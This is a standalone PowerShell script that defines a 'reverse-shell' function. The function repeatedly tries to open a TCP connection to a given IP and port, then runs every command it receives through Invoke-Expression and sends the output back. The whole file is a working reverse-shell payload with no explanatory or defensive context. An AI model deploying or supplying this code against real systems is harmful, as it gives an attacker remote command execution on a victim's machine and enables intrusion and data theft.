using namespace 'system.io'
using namespace 'system.net'
using namespace 'system.text'
using namespace 'system.threading'
using namespace 'system.net.sockets'

function reverse-shell {
    param(
        [Parameter(Position=0, Mandatory)]
        [ipaddress]$ip,
        [Parameter(Position=1)]
        [ValidateRange(1,65535)]
        [int]$port=4444
    )
    begin{
        do {
            [thread]::Sleep(1000)
            try {
                $TCPClient = [tcpclient]::new($ip, $port)
            }
            catch {}
        } until ($TCPClient.Connected)
        $NetworkStream = $TCPClient.GetStream()
        $StreamWriter = [streamwriter]($NetworkStream)
        function WriteToStream ($String) {
            begin{
                [byte[]]$script:Buffer = 0..$TCPClient.ReceiveBufferSize | % { 0 }
                $StreamWriter.Write($String + 'POWERSHELL> ')
                $StreamWriter.Flush()
            }
        }
        WriteToStream ''
        while (($BytesRead = $NetworkStream.Read($Buffer, 0, $Buffer.Length)) -gt 0) {
            $Command = ([encoding]::UTF8).GetString($Buffer, 0, $BytesRead - 1)
            $Output = try {
                iex $Command 2>&1 | Out-String
            }
            catch {
                $_ | Out-String
            }
            WriteToStream ($Output)
        }
        $StreamWriter.Close()
    }
}
